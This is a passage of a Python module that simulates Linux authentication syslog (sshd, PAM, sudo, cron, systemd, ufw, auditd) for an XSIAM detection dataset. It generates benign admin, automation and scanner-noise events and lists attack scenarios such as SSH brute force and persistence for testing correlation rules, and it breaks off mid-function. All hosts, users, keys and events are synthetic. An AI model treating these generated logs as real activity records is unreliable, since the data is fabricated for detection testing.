# modules/linux_auth.py
# Linux authentication syslog (sshd, PAM, sudo, su, cron, systemd-logind, shadow-utils,
# pam_duo, and the audisp-syslog copy of auditd records) for the XSIAM linux_linux_raw
# dataset.
#
# Collection: a Broker VM Syslog applet, Format=Raw, Vendor=linux, Product=linux, on its
# own port (linux_auth_config.syslog_port, 1520). Plain syslog has no routing key in the
# body, so this source is kept apart from the other syslog listeners by port, as ESXi is.
# The Marketplace "Linux Events Collection" pack parses and models it:
#   - Parsing: an RFC 3339 / ISO 8601 stamp with an offset sets _time exactly. An RFC 3164
#     stamp ("Dec  4 21:45:00") is read as UTC, so a server logging local time would land
#     hours off. Every line here is ISO 8601 in UTC ("+00:00"), the rsyslog high-precision
#     file format, from servers set to UTC as the pack's README recommends.
#   - Modeling: the auth branch takes syslog facilities 4 (auth), 10 (authpriv) and 13;
#     the cron branch takes 9; everything else falls to the generic branch. The facility
#     on each line is the one the daemon really uses (sshd AUTH on Ubuntu and AUTHPRIV on
#     RHEL, pam_unix and sudo AUTHPRIV, systemd-logind and shadow-utils AUTH, cron CRON,
#     audisp-syslog USER, systemd and chronyd DAEMON, kernel/ufw KERN). The daemon and
#     kernel lines land in the pack's generic branch: host, process and message only.
#
# Analytics: Cortex publishes no analytic for this data source (it is not in "Alerts by
# data source"). Every threat feeds correlation rules and hunting only, so ANALYTIC_ALERTS
# is empty and nothing is offered on demand. Keys carry the wip_ prefix until a rule built
# on them has been seen to alert.
#
# Estate: the servers come from linux_auth_config.hosts. The three published web servers
# are the Apache httpd module's servers (same addresses), so the web logs, the firewall's
# DMZ traffic and these SSH logs describe the same machines. People are the estate's own
# users (SSSD-joined to AD, short names, UIDs from the user's domain RID), drawn only from
# the departments that administer each kind of server.

import base64
import hashlib
import random
import time
import zlib
from datetime import datetime, timedelta, timezone

try:
    from modules import mgmt_plane
    from modules.azure_common import activity_weight
    from modules.session_utils import (correlated_or_random_user, focus_source_ip,
                                        get_user_by_name, pickable_users,
                                        random_external_ip, rare_external_ip, user_rid)
except ImportError:
    import mgmt_plane
    from azure_common import activity_weight
    from session_utils import (correlated_or_random_user, focus_source_ip,
                               get_user_by_name, pickable_users,
                               random_external_ip, rare_external_ip, user_rid)


NAME = "Linux Auth"
DESCRIPTION = ("Simulates Linux auth syslog (sshd, PAM, sudo, cron, useradd, auditd) for the "
               "XSIAM linux_linux_raw dataset.")
XSIAM_PARSER = "linux_linux_raw"
CONFIG_KEY = "linux_auth_config"
XSIAM_VENDOR = "linux"
XSIAM_PRODUCT = "linux"
NATIVE_TRANSPORT = "syslog"
SOURCE_IDENTIFIER = "af01292940d7426594d3d3e55ae17ee0"   # Cribl generic UUID -> linux_linux_raw

# A dozen servers with cron, Ansible, deploys and admins: busier than ESXi, far below the
# 1/s default. linux_auth_config.event_interval overrides it.
EVENT_INTERVAL = 15.0

# No Cortex analytic reads linux_linux_raw: nothing is offered on demand.
ANALYTIC_ALERTS = {}

last_threat_event_time = 0

# ── Syslog facilities and severities ──────────────────────────────────────────
_KERN, _USER, _DAEMON, _AUTH, _CRON, _AUTHPRIV = 0, 1, 3, 4, 9, 10
_ALERT, _ERR, _WARNING, _NOTICE, _INFO = 1, 3, 4, 5, 6


def _pri(facility, severity):
    return facility * 8 + severity


# ── Threat catalog ─────────────────────────────────────────────────────────────
_THREATS = [
    {"event": "wip_ssh_brute_force",   "weight": 16},
    {"event": "wip_ssh_user_spray",    "weight": 12},
    {"event": "wip_root_ssh_external", "weight": 6},
    {"event": "wip_sudo_brute",        "weight": 10},
    {"event": "wip_sudo_shell",        "weight": 10},
    {"event": "wip_authorized_keys",   "weight": 7},
    {"event": "wip_cron_persistence",  "weight": 7},
    {"event": "wip_user_backdoor",     "weight": 6},
    {"event": "wip_kernel_module_load", "weight": 5},
    {"event": "wip_promiscuous_sniff", "weight": 5},
]


def get_threat_names():
    """Every threat name; long-running sessions emit them all."""
    return [t["event"] for t in _THREATS]


def get_threat_info():
    """Same shape the ESXi and firewall modules expose. None is analytic, so the
    on-demand list stays empty."""
    return [{"event": t["event"], "display_name": t["event"], "analytic": False,
             "xsiam_alert": None, "weight": t["weight"]} for t in _THREATS]


# ── Config ──────────────────────────────────────────────────────────────────────

def _conf(config):
    return (config or {}).get(CONFIG_KEY, {}) or {}


def _hosts(config):
    """The Linux servers. Without a configured inventory, the Apache module's published
    web servers are the only Linux machines the estate is known to have."""
    hosts = [h for h in _conf(config).get("hosts") or []
             if isinstance(h, dict) and h.get("hostname") and h.get("ip")]
    if hosts:
        return hosts
    ips = (config.get("apache_config") or {}).get("server_ips") or ["10.0.10.50"]
    return [{"hostname": f"cmh-web{i + 1:02d}", "ip": ip, "role": "web", "distro": "ubuntu"}
            for i, ip in enumerate(ips)]


def _exposed_hosts(config):
    """Servers whose sshd is reachable from the internet (the partner SFTP server)."""
    return [h for h in _hosts(config) if h.get("exposed")] or _hosts(config)[:1]


def _hosts_by_role(config, *roles):
    return [h for h in _hosts(config) if h.get("role") in roles]


# Which departments administer which kind of server. IT reaches everything.
_ROLE_DEPTS = {
    "web":        ("IT", "DevOps", "Engineering"),
    "app":        ("IT", "DevOps", "Engineering"),
    "db":         ("IT", "DevOps", "DataScience"),
    "ci":         ("IT", "DevOps"),
    "scm":        ("IT", "DevOps"),
    "monitoring": ("IT", "DevOps", "Engineering"),
    "automation": ("IT", "DevOps"),
    "log":        ("IT", "Security"),
    "sftp":       ("IT",),
}
# Share of each department that holds a Linux login at all (a stable subset, so the same
# few people keep appearing). Engineering is large and mostly works in the cloud.
_DEPT_SHARE = {"IT": 60, "DevOps": 70, "Security": 35, "DataScience": 15, "Engineering": 4}

# Local accounts and where they come from.
_LOCAL_UIDS = {"root": 0, "ansible": 1001, "deploy": 1002, "svc_backup": 1003, "postgres": 26}


def _h(s):
    return zlib.crc32(s.encode())


def _stable(seed, lo, hi):
    return lo + _h(seed) % (hi - lo + 1)


# ── Time and line building ──────────────────────────────────────────────────────

def _ts(dt):
    """rsyslog RFC 3339 high-precision stamp, UTC: 2026-12-04T21:45:00.123456+00:00."""
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond:06d}+00:00"


class _Seq:
    """Lines of one burst on one host, laid out on a relative clock and shifted at the
    end so the LAST line is stamped now: a sequence never runs past wall clock."""

    def __init__(self, host):
        self.host = host
        self.t = 0.0
        self.items = []

    def gap(self, lo, hi=None):
        self.t += lo if hi is None else random.uniform(lo, hi)

    def add(self, facility, severity, tag, msg):
        """msg is a string, or a callable taking the line's datetime (audit stamps)."""
        self.t += random.uniform(0.0005, 0.03)
        self.items.append((self.t, _pri(facility, severity), tag, msg))

    def lines(self):
        now = datetime.now(timezone.utc)
        out = []
        for t, pri, tag, msg in self.items:
            dt = now - timedelta(seconds=self.t - t)
            body = msg(dt) if callable(msg) else msg
            out.append(f"<{pri}>{_ts(dt)} {self.host['hostname']} {tag}: {body}")
        return out


def _rhel(host):
    return host.get("distro") == "rhel"


def _sshd_fac(host):
    """sshd_config SyslogFacility: AUTH on Debian/Ubuntu, AUTHPRIV on RHEL."""
    return _AUTHPRIV if _rhel(host) else _AUTH


def _logind_pid(host):
    return _stable("logind:" + host["hostname"], 600, 1400)


def _systemd_ident(host, unit, description):
    """How systemd names a unit in its job messages. Debian and Ubuntu build systemd with
    status-unit-format-default=combined ("unit - Description"); CentOS Stream / RHEL 9
    keep the upstream default, the description alone."""
    return description if _rhel(host) else f"{unit} - {description}"


def _systemd(seq, msg):
    """systemd[1] through rsyslog: facility daemon."""
    seq.add(_DAEMON, _INFO, "systemd[1]", msg)


def _iface(host):
    """VMXNET3 NIC name: ens160 on the Ubuntu VMs, ens192 on the RHEL ones."""
    return host.get("iface") or ("ens192" if _rhel(host) else "ens160")


def _mac(seed):
    """A stable VMware MAC (OUI 00:50:56)."""
    c = _h("mac:" + seed)
    return f"00:50:56:{(c >> 16) & 0x3f:02x}:{(c >> 8) & 0xff:02x}:{c & 0xff:02x}"


def _gateway(host):
    return host["ip"].rsplit(".", 1)[0] + ".1"


def _kernel(seq, severity, msg):
    """A kernel line through rsyslog imklog. keepKernelTimestamp is off by default, so the
    [uptime] prefix is not kept."""
    seq.add(_KERN, severity, "kernel", msg)


def _ufw_line(host, label, src, dst, proto_tail, ttl, dst_mac=None):
    return (f"[{label}] IN={_iface(host)} OUT= MAC={dst_mac or _mac(host['hostname'])}:"
            f"{_mac('gw:' + _gateway(host))}:08:00 SRC={src} DST={dst} {proto_tail.format(ttl=ttl)}")


class _UfwLimit:
    """ufw's `limit 22/tcp`: the recent module drops a source's 6th new connection inside
    30 s, and the drop is logged as [UFW LIMIT BLOCK] at most 3/min (burst 5). Hosts without
    `firewall: ufw` never block."""

    def __init__(self, seq, src):
        self.seq, self.src = seq, src
        self.on = seq.host.get("firewall") == "ufw"
        self.hits = []
        self.tokens, self.refill_at = 5.0, 0.0

    def connect(self, port):
        """True when the SYN reaches sshd; False (and a log line, rate-limited) when dropped."""
        if not self.on:
            return True
        now = self.seq.t
        self.hits = [t for t in self.hits if now - t < 30] + [now]
        if len(self.hits) < 6:
            return True
        self.tokens = min(5.0, self.tokens + (now - self.refill_at) / 20.0)
        self.refill_at = now
        if self.tokens >= 1:
            self.tokens -= 1
            h = self.seq.host
            _kernel(self.seq, _WARNING, _ufw_line(
                h, "UFW LIMIT BLOCK", self.src, h["ip"],
                f"LEN=60 TOS=0x00 PREC=0x00 TTL={{ttl}} ID={random.randint(1, 65535)} DF PROTO=TCP "
                f"SPT={port} DPT=22 WINDOW=64240 RES=0x00 SYN URGP=0", ttl=random.randint(42, 54)))
        return False


_LOGIN_SEQ = {}


def _login_session(host):
    """systemd-logind session numbers are a per-host running counter."""
    n = _LOGIN_SEQ.get(host["hostname"]) or _stable("ses:" + host["hostname"], 2000, 30000)
    _LOGIN_SEQ[host["hostname"]] = n + 1
    return n


def _pid():
    return random.randint(20000, 990000)


def _port():
    return random.randint(32768, 60999)


def _fingerprint(seed):
    """An OpenSSH SHA256 key fingerprint (43 base64 chars, no padding), stable per seed."""
    return base64.b64encode(hashlib.sha256(seed.encode()).digest()).decode().rstrip("=")


def _key(account, seed=None):
    kind = "RSA" if _h("kt:" + (seed or account)) % 4 == 0 else "ED25519"
    return f"{kind} SHA256:{_fingerprint('key:' + (seed or account))}"


# ── People ───────────────────────────────────────────────────────────────────────

_PEOPLE = {}


def _profiles(config, ctx):
    return ctx if ctx else (config.get("user_profiles") or {})


def _linux_people(config, ctx):
    """Users who hold a Linux login: a stable share of the departments that run servers.
    Cached per roster and size (onboarding grows it)."""
    src = _profiles(config, ctx)
    key = id(src)
    hit = _PEOPLE.get(key)
    if hit and hit[0] is src and hit[1] == len(src):
        return hit[2]
    names = pickable_users(src) if ctx else list(src)
    people = []
    for u in names:
        dept = (src.get(u) or {}).get("department")
        share = _DEPT_SHARE.get(dept)
        if share and _h("lnx:" + u) % 100 < share:
            people.append(u)
    _PEOPLE[key] = (src, len(src), people)
    return people


def _dept(config, ctx, user):
    return (_profiles(config, ctx).get(user) or {}).get("department")


def _user_hosts(config, ctx, user):
    """The 1-4 servers this person works on, out of the ones their department runs."""
    dept = _dept(config, ctx, user)
    allowed = [h for h in _hosts(config)
               if dept in _ROLE_DEPTS.get(h.get("role"), ("IT",)) or dept == "IT"]
    if not allowed:
        return []
    allowed.sort(key=lambda h: _h(f"uh:{user}:{h['hostname']}"))
    return allowed[:1 + _h("nh:" + user) % 4]


def _uid(user):
    """Local accounts keep their fixed UID. Domain users get SSSD's algorithmic ID
    mapping, slice base + RID, so the UID lines up with the Windows SID."""
    if user in _LOCAL_UIDS:
        return _LOCAL_UIDS[user]
    rid = user_rid(user)
    if rid is None:                     # a local account outside the directory (partners)
        return _stable("luid:" + user, 1100, 1199)
    return 1870800000 + rid


def _person(config, ctx, host=None):
    """(username, source_ip) of a person with a Linux login, preferring someone active
    right now so the SSH session lines up with their other feeds. Under Bad User the
    one-user roster makes this the target, from their own computer."""
    people = _linux_people(config, ctx)
    user = None
    if ctx and random.random() < 0.4:
        info = correlated_or_random_user(ctx, preferred_device_type="workstation")
        if info and info.get("username") in people:
            user = info["username"]
    if user is None:
        if host is not None:
            here = [u for u in people
                    if host["hostname"] in {h["hostname"] for h in _user_hosts(config, ctx, u)}]
            people = here or people
        if people:
            user = random.choice(people)
        elif ctx:                       # Bad User roster outside the server departments
            user = random.choice(pickable_users(ctx))
        else:
            user = "it.admin"
    return user, _person_source(config, ctx, user)


def _person_source(config, ctx, user):
    focused = focus_source_ip()
    if focused:
        return focused
    info = get_user_by_name(ctx, user, "workstation") if ctx else None
    own = (info or {}).get("ip")
    admin_dept = _dept(config, ctx, user) in ("IT", "DevOps", "Security")
    if not own or (admin_dept and random.random() < 0.55):
        return mgmt_plane.admin_source(config)
    return own


def _auth_method(user):
    """Stable per person: some use keys, the rest password + Duo (pam_duo)."""
    return "publickey" if _h("am:" + user) % 3 == 0 else "keyboard-interactive/pam"


def _home(user):
    return "/root" if user == "root" else f"/home/{user}"


# ── Line groups ──────────────────────────────────────────────────────────────────

def _ssh_open(seq, user, src, method, pid, port, key=None, duo=True, uid=None):
    """A successful SSH logon: (pam_duo,) Accepted, pam session opened, logind session."""
    h = seq.host
    if method == "keyboard-interactive/pam" and duo:
        seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]", f"Successful Duo login for '{user}' from {src}")
    tail = f": {key}" if method == "publickey" else ""
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]",
            f"Accepted {method} for {user} from {src} port {port} ssh2{tail}")
    seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]",
            f"pam_unix(sshd:session): session opened for user {user}(uid={_uid(user) if uid is None else uid}) by (uid=0)")
    sid = _login_session(h)
    seq.add(_AUTH, _INFO, f"systemd-logind[{_logind_pid(h)}]", f"New session {sid} of user {user}.")
    _systemd(seq, "Started " + _systemd_ident(h, f"session-{sid}.scope", f"Session {sid} of User {user}") + ".")
    return sid


def _ssh_close(seq, user, src, pid, port, sid):
    h = seq.host
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]",
            f"Received disconnect from {src} port {port}:11: disconnected by user")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]", f"Disconnected from user {user} {src} port {port}")
    seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]", f"pam_unix(sshd:session): session closed for user {user}")
    lp = _logind_pid(h)
    seq.add(_AUTH, _INFO, f"systemd-logind[{lp}]", f"Session {sid} logged out. Waiting for processes to exit.")
    _systemd(seq, f"session-{sid}.scope: Deactivated successfully.")
    seq.add(_AUTH, _INFO, f"systemd-logind[{lp}]", f"Removed session {sid}.")


def _sudo(seq, user, cmd, tty=None, run_as="root", pwd=None):
    """A permitted sudo command (syslog_goodpri notice) with its pam session. cmd may be a
    callable taking the line's datetime."""
    where = f"TTY=pts/{tty} ; " if tty is not None else ""
    head = f"   {user} : {where}PWD={pwd or _home(user)} ; USER={run_as} ; COMMAND="
    seq.add(_AUTHPRIV, _NOTICE, "sudo",
            (lambda dt: head + cmd(dt)) if callable(cmd) else head + cmd)
    seq.add(_AUTHPRIV, _INFO, "sudo",
            f"pam_unix(sudo:session): session opened for user {run_as}(uid={_uid(run_as)}) "
            f"by {user}(uid={_uid(user)})")


def _sudo_end(seq, run_as="root"):
    seq.add(_AUTHPRIV, _INFO, "sudo", f"pam_unix(sudo:session): session closed for user {run_as}")


def _cron_tag(host, pid):
    return f"CROND[{pid}]" if _rhel(host) else f"CRON[{pid}]"


def _cron_run(seq, cmd, user="root"):
    h = seq.host
    pid = _pid()
    svc = "crond" if _rhel(h) else "cron"
    seq.add(_AUTHPRIV, _INFO, _cron_tag(h, pid),
            f"pam_unix({svc}:session): session opened for user {user}(uid={_uid(user)}) by (uid=0)")
    seq.add(_CRON, _INFO, _cron_tag(h, pid), f"({user}) CMD ({cmd})")
    seq.add(_AUTHPRIV, _INFO, _cron_tag(h, pid), f"pam_unix({svc}:session): session closed for user {user}")


def _audit(seq, path, key, auid, comm, exe, ses, nametype="NORMAL", syscall=257):
    """auditd SYSCALL + PATH records as the audisp-syslog plugin forwards them (LOG_USER).
    The audit stamp is the line's own time, so both records share one serial."""
    if not seq.host.get("auditd"):
        return
    serial = random.randint(100000, 999999)
    ppid, pid = _pid(), _pid()
    stamp = {}

    def syscall_rec(dt):
        stamp["e"] = f"{dt.timestamp():.3f}"
        return (f"type=SYSCALL msg=audit({stamp['e']}:{serial}): arch=c000003e syscall={syscall} "
                f"success=yes exit=3 a0=ffffff9c a1=7ffc{random.randint(0, 0xffffffff):08x} a2=441 "
                f"a3=1b6 items=2 ppid={ppid} pid={pid} auid={auid} uid=0 gid=0 euid=0 suid=0 "
                f"fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts{ses % 4} ses={ses} comm=\"{comm}\" "
                f"exe=\"{exe}\" subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 "
                f"key=\"{key}\"")

    def path_rec(dt):
        return (f"type=PATH msg=audit({stamp.get('e', f'{dt.timestamp():.3f}')}:{serial}): item=1 "
                f"name=\"{path}\" inode={random.randint(100000, 9999999)} dev=fd:00 mode=0100600 "
                f"ouid=0 ogid=0 rdev=00:00 obj=system_u:object_r:admin_home_t:s0 "
                f"nametype={nametype} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0")

    seq.add(_USER, _INFO, "audisp-syslog", syscall_rec)
    seq.add(_USER, _INFO, "audisp-syslog", path_rec)


# ── Benign ─────────────────────────────────────────────────────────────────────────

_ROLE_COMMANDS = {
    "web": ["/usr/bin/systemctl status apache2", "/usr/sbin/apachectl configtest",
            "/usr/bin/systemctl reload apache2", "/usr/bin/tail -n 200 /var/log/apache2/error.log",
            "/usr/bin/certbot certificates"],
    "app": ["/usr/bin/systemctl restart orders-api.service", "/usr/bin/journalctl -u orders-api -n 100 --no-pager",
            "/usr/bin/docker ps", "/usr/bin/docker logs --tail 100 orders-api",
            "/usr/bin/systemctl status inventory-worker.service"],
    "db": ["/usr/bin/systemctl status postgresql-16", "/usr/bin/du -sh /var/lib/pgsql/16/data",
           "/usr/bin/tail -n 100 /var/lib/pgsql/16/data/log/postgresql-Thu.log"],
    "ci": ["/usr/bin/systemctl status jenkins", "/usr/bin/journalctl -u jenkins -n 200 --no-pager",
           "/usr/bin/df -h /var/lib/jenkins", "/usr/bin/systemctl restart jenkins"],
    "scm": ["/usr/bin/systemctl status bitbucket", "/usr/bin/df -h /var/atlassian",
            "/usr/bin/tail -n 200 /var/atlassian/application-data/bitbucket/log/atlassian-bitbucket.log"],
    "monitoring": ["/usr/bin/systemctl restart grafana-server", "/usr/bin/systemctl status prometheus",
                   "/usr/bin/journalctl -u grafana-server -n 100 --no-pager"],
    "automation": ["/usr/bin/systemctl status awx-task", "/usr/bin/du -sh /var/lib/awx/projects"],
    "log": ["/usr/bin/systemctl status rsyslog", "/usr/bin/du -sh /var/log/remote",
            "/usr/bin/systemctl restart rsyslog"],
    "sftp": ["/usr/bin/du -sh /srv/sftp", "/usr/bin/ls -la /srv/sftp/inbound"],
}
_COMMON_COMMANDS = {
    "ubuntu": ["/usr/bin/apt update", "/usr/bin/apt list --upgradable", "/usr/bin/df -h",
               "/usr/bin/systemctl list-units --failed", "/usr/bin/ss -tlnp"],
    "rhel": ["/usr/bin/dnf check-update", "/usr/bin/df -h", "/usr/bin/systemctl list-units --failed",
             "/usr/bin/ss -tlnp"],
}
_ROLE_CRON = {
    "web": ["/usr/bin/certbot -q renew"],
    "app": ["/opt/orders/bin/purge-tmp.sh"],
    "db": ["/usr/local/bin/pg_backup.sh nightly"],
    "ci": ["/usr/bin/find /var/lib/jenkins/workspace -maxdepth 1 -mtime +14 -exec rm -rf {} +"],
    "scm": ["/opt/atlassian/bitbucket/bin/gc-repos.sh"],
    "monitoring": ["/usr/local/bin/prom_snapshot.sh"],
    "log": ["/usr/sbin/logrotate /etc/logrotate.d/remote"],
    "sftp": ["/usr/local/bin/sftp_sweep.sh /srv/sftp/inbound"],
}
_DISTRO_CRON = {
    "ubuntu": ["   cd / && run-parts --report /etc/cron.hourly",
               "command -v debian-sa1 > /dev/null && debian-sa1 1 1"],
    "rhel": ["run-parts /etc/cron.hourly", "/usr/lib64/sa/sa1 1 1"],
}


def _distro(host):
    return "rhel" if _rhel(host) else "ubuntu"


def _b_admin_session(config, ctx):
    """A person signs in, runs a few sudo commands for their kind of server, signs out."""
    user, src = _person(config, ctx)
    hosts = _user_hosts(config, ctx, user) or _hosts(config)
    host = random.choice(hosts)
    seq = _Seq(host)
    pid, port, method = _pid(), _port(), _auth_method(user)
    if method == "keyboard-interactive/pam" and random.random() < 0.08:
        # a mistyped password first, then the real one
        seq.add(_AUTHPRIV, _NOTICE, f"sshd[{pid}]",
                f"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh "
                f"ruser= rhost={src}  user={user}")
        seq.add(_sshd_fac(host), _INFO, f"sshd[{pid}]",
                f"Failed keyboard-interactive/pam for {user} from {src} port {port} ssh2")
        seq.gap(3, 9)
    sid = _ssh_open(seq, user, src, method, pid, port, key=_key(user))
    tty = random.randint(0, 3)
    pool = _ROLE_COMMANDS.get(host.get("role"), []) + _COMMON_COMMANDS[_distro(host)]
    for cmd in random.sample(pool, k=min(len(pool), random.randint(0, 3))):
        seq.gap(8, 120)
        _sudo(seq, user, cmd, tty=tty)
        seq.gap(0.2, 4)
        _sudo_end(seq)
    if host.get("role") == "db" and random.random() < 0.15:
        seq.gap(10, 60)
        seq.add(_AUTHPRIV if _rhel(host) else _AUTH, _NOTICE, "su", f"(to postgres) {user} on pts/{tty}")
        seq.add(_AUTHPRIV, _INFO, "su",
                f"pam_unix(su-l:session): session opened for user postgres(uid=26) by {user}(uid={_uid(user)})")
        seq.gap(30, 300)
        seq.add(_AUTHPRIV, _INFO, "su", "pam_unix(su-l:session): session closed for user postgres")
    seq.gap(20, 900)
    _ssh_close(seq, user, src, pid, port, sid)
    return seq.lines()


_ANSIBLE_MODULES = ("setup", "apt", "dnf", "copy", "template", "systemd", "file", "lineinfile", "stat")


def _automation_host(config):
    h = _hosts_by_role(config, "automation")
    return h[0]["ip"] if h else mgmt_plane.admin_source(config)


def _b_ansible(config, ctx):
    """An Ansible / AWX job: key login from the automation server, sudo BECOME per task."""
    host = random.choice([h for h in _hosts(config) if h.get("role") != "automation"] or _hosts(config))
    src = _automation_host(config)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "ansible", src, "publickey", pid, port, key=_key("ansible"))
    tmp_pid = random.randint(10000, 99999)
    reloaded = False
    mods = [m for m in _ANSIBLE_MODULES if not (m == "apt" and _rhel(host)) and not (m == "dnf" and not _rhel(host))]
    for mod in ["setup"] + random.sample(mods, k=random.randint(1, 5)):
        seq.gap(1.5, 12)
        become = "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(32))
        rnd = random.randint(10**14, 10**15 - 1)
        # The temp dir is named from the controller's clock a moment before the sudo line.
        _sudo(seq, "ansible",
              lambda dt, b=become, m=mod, r=rnd: (
                  f"/bin/sh -c 'echo BECOME-SUCCESS-{b} ; /usr/bin/python3 /home/ansible/.ansible/"
                  f"tmp/ansible-tmp-{dt.timestamp() - 0.4:.4f}-{tmp_pid}-{r}/AnsiballZ_{m}.py'"))
        seq.gap(0.5, 6)
        if mod in ("template", "lineinfile") and not reloaded and random.random() < 0.15:
            _sshd_reload(seq)          # the task changed sshd_config; its handler reloads sshd
            reloaded = True
        _sudo_end(seq)
    seq.gap(1, 4)
    _ssh_close(seq, "ansible", src, pid, port, sid)
    return seq.lines()


def _sshd_reload(seq):
    """systemctl reload of sshd: the master process re-execs on SIGHUP and logs its
    listeners again."""
    h = seq.host
    unit, desc = ("sshd.service", "OpenSSH server daemon") if _rhel(h) else \
        ("ssh.service", "OpenBSD Secure Shell server")
    ident = _systemd_ident(h, unit, desc)
    mpid = _stable("sshd-master:" + h["hostname"], 700, 1500)
    _systemd(seq, f"Reloading {ident}...")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Received SIGHUP; restarting.")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Server listening on 0.0.0.0 port 22.")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{mpid}]", "Server listening on :: port 22.")
    _systemd(seq, f"Reloaded {ident}.")


def _b_deploy(config, ctx):
    """A Jenkins deploy job: key login as deploy, restart the service, sign out."""
    targets = _hosts_by_role(config, "app", "web") or _hosts(config)
    host = random.choice(targets)
    ci = _hosts_by_role(config, "ci")
    src = ci[0]["ip"] if ci else mgmt_plane.admin_source(config)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "deploy", src, "publickey", pid, port, key=_key("deploy"))
    svc = "apache2" if host.get("role") == "web" else random.choice(("orders-api", "inventory-worker"))
    seq.gap(5, 40)
    _sudo(seq, "deploy", f"/usr/bin/systemctl restart {svc}.service", pwd="/opt/deploy")
    seq.gap(1, 8)
    _sudo_end(seq)
    seq.gap(1, 5)
    _ssh_close(seq, "deploy", src, pid, port, sid)
    return seq.lines()


def _b_backup(config, ctx):
    """The backup server pulls a database dump over SSH."""
    targets = _hosts_by_role(config, "db") or _hosts(config)
    host = random.choice(targets)
    src = (config.get("server_roles") or {}).get("backup01") or "10.1.5.20"
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, "svc_backup", src, "publickey", pid, port, key=_key("svc_backup"))
    seq.gap(2, 10)
    _sudo(seq, "svc_backup", "/usr/bin/pg_dumpall --clean", run_as="postgres", pwd="/var/backups")
    seq.gap(60, 600)
    _sudo_end(seq, run_as="postgres")
    seq.gap(1, 5)
    _ssh_close(seq, "svc_backup", src, pid, port, sid)
    return seq.lines()


def _b_cron(config, ctx):
    host = random.choice(_hosts(config))
    seq = _Seq(host)
    jobs = _DISTRO_CRON[_distro(host)] + _ROLE_CRON.get(host.get("role"), [])
    _cron_run(seq, random.choice(jobs))
    return seq.lines()


def _partners(config):
    return _conf(config).get("sftp_partners") or ["acme_edi", "globex_ftp", "initech_xfer"]


def _b_partner_sftp(config, ctx):
    """A partner drops or collects files on the SFTP server from their own fixed address."""
    host = random.choice(_hosts_by_role(config, "sftp") or _exposed_hosts(config))
    partner = random.choice(_partners(config))
    src = rare_external_ip("linux-sftp-partner:" + partner)
    seq = _Seq(host)
    pid, port = _pid(), _port()
    sid = _ssh_open(seq, partner, src, "password", pid, port)
    seq.add(_sshd_fac(host), _INFO, f"sshd[{pid}]", f"subsystem request for sftp by user {partner}")
    seq.gap(2, 90)
    _ssh_close(seq, partner, src, pid, port, sid)
    return seq.lines()


def _b_internet_noise(config, ctx):
    """What any internet-facing sshd sees all day: scanners that connect and leave."""
    host = random.choice(_exposed_hosts(config))
    src = random_external_ip(config)
    seq = _Seq(host)
    pid, port, fac = _pid(), _port(), _sshd_fac(host)
    roll = random.random()
    if roll < 0.4:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port} [preauth]")
    elif roll < 0.65:
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Received disconnect from {src} port {port}:11: Bye Bye [preauth]")
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Disconnected from {src} port {port} [preauth]")
    elif roll < 0.8:
        seq.add(fac, _ERR, f"sshd[{pid}]",
                f"error: kex_exchange_identification: Connection closed by remote host")
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by {src} port {port}")
    else:
        user = random.choice(("admin", "test", "user", "ubuntu", "oracle"))
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Invalid user {user} from {src} port {port}")
        seq.add(fac, _INFO, f"sshd[{pid}]", f"Connection closed by invalid user {user} {src} port {port} [preauth]")
    return seq.lines()


# Timer-driven units: (unit, description, lines the unit itself logs)
_TIMER_UNITS = {
    "ubuntu": [("apt-daily.service", "Daily apt download activities", []),
               ("apt-daily-upgrade.service", "Daily apt upgrade and clean activities", []),
               ("logrotate.service", "Rotate log files", []),
               ("man-db.service", "Daily man-db regeneration", []),
               ("sysstat-collect.service", "system activity accounting tool", []),
               ("systemd-tmpfiles-clean.service", "Cleanup of Temporary Directories", []),
               ("motd-news.service", "Message of the Day", [])],
    "rhel": [("dnf-makecache.service", "dnf makecache",
              [("dnf", "Metadata cache refreshed recently.")]),
             ("logrotate.service", "Rotate log files", []),
             ("sysstat-collect.service", "system activity accounting tool", []),
             ("systemd-tmpfiles-clean.service", "Cleanup of Temporary Directories", [])],
}


def _b_systemd_timer(config, ctx):
    """A timer fires a oneshot unit: Starting, its own output, Deactivated, Finished."""
    host = random.choice(_hosts(config))
    unit, desc, output = random.choice(_TIMER_UNITS[_distro(host)])
    ident = _systemd_ident(host, unit, desc)
    seq = _Seq(host)
    _systemd(seq, f"Starting {ident}...")
    for tag, msg in output:
        seq.gap(0.5, 8)
        seq.add(_DAEMON, _INFO, f"{tag}[{_pid()}]", msg)
    seq.gap(0.05, 20)
    _systemd(seq, f"{unit}: Deactivated successfully.")
    _systemd(seq, f"Finished {ident}.")
    return seq.lines()


def _b_ufw_noise(config, ctx):
    """The commonest [UFW BLOCK] line on a server LAN: the gateway's IGMP membership
    query, which ufw's default policy drops (mDNS and SSDP it allows)."""
    hosts = [h for h in _hosts(config) if h.get("firewall") == "ufw"]
    if not hosts:
        return _b_cron(config, ctx)
    host = random.choice(hosts)
    seq = _Seq(host)
    _kernel(seq, _WARNING, _ufw_line(host, "UFW BLOCK", _gateway(host), "224.0.0.1",
                                     "LEN=36 TOS=0x00 PREC=0xC0 TTL={ttl} ID=0 DF PROTO=2", ttl=1,
